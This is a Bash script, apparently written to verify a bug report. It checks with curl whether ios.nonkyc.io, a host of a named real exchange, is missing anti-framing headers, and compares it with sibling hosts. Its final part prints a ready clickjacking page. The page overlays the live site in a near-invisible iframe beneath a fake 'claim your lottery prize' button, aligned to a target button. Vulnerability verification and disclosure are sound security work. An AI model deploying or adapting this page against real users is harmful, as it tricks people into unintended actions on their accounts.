#!/usr/bin/env bash
# nonkyc.io ios PWA 前沿检查：ios.nonkyc.io 缺失 X-Frame-Options / CSP frame-ancestors
# 用法: ./nonkyc_ios_frame_headers.sh [host]
# 注意: 必须 --noproxy '*' 直连；必须 GET（不要 HEAD）

set -u
H="${1:-ios.nonkyc.io}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

echo "===== [1] 目标自身响应头 (期望: 无 x-frame-options / 无 content-security-policy)"
curl -sS -m 20 --noproxy '*' -D - -o /tmp/nonkyc_ios.body -A "$UA" "https://$H/" \
  | grep -iE '^HTTP/|^content-type:|^x-frame-options:|^content-security-policy:|^strict-transport-security:|^x-content-type-options:'

echo "----- body size / title (PWA shell 判据)"
wc -c < /tmp/nonkyc_ios.body
grep -oE '<title>[^<]*</title>' /tmp/nonkyc_ios.body

echo
echo "===== [2] 同域对照 (期望: 两者均带 XFO: SAMEORIGIN 或 frame-ancestors 'self')"
for u in https://nonkyc.io/login/ https://api.nonkyc.io/api/v2/time https://mobileapi.nonkyc.io/openapi.json; do
  echo "== $u"
  curl -sS -m 20 --noproxy '*' -D - -o /dev/null -A "$UA" "$u" \
    | grep -iE '^HTTP/|^content-type:|^x-frame-options:|frame-ancestors'
done

echo
echo "===== [3] 判定"
echo "目标缺 XFO 且 CSP 无 frame-ancestors，同域其它主机均有 ⇒ 该主机漏配，任意 Origin 可 iframe 嵌入做点击劫持。"

cat <<'HTML'
<!-- attack.html：放到验证者控制的任意 http/https origin（实验室可 http://127.0.0.1:PORT） -->
<!doctype html>
<html><head><meta charset="utf-8"><title>领取奖励</title></head>
<body style="margin:0;font-family:sans-serif">
  <iframe src="https://ios.nonkyc.io/"
          style="width:100%;height:100vh;opacity:0.02;position:absolute;top:0;left:0;border:0;z-index:10"></iframe>
  <div style="position:relative;z-index:11;padding:40px">
    <h2>恭喜，您获得一次抽奖机会</h2>
    <!-- 按钮像素位置需与 iframe 内真实目标按钮对齐 -->
    <button style="position:absolute;top:180px;left:240px;width:200px;height:48px;background:#e4393c;color:#fff;border:0;font-size:18px">立即领取</button>
  </div>
</body></html>
HTML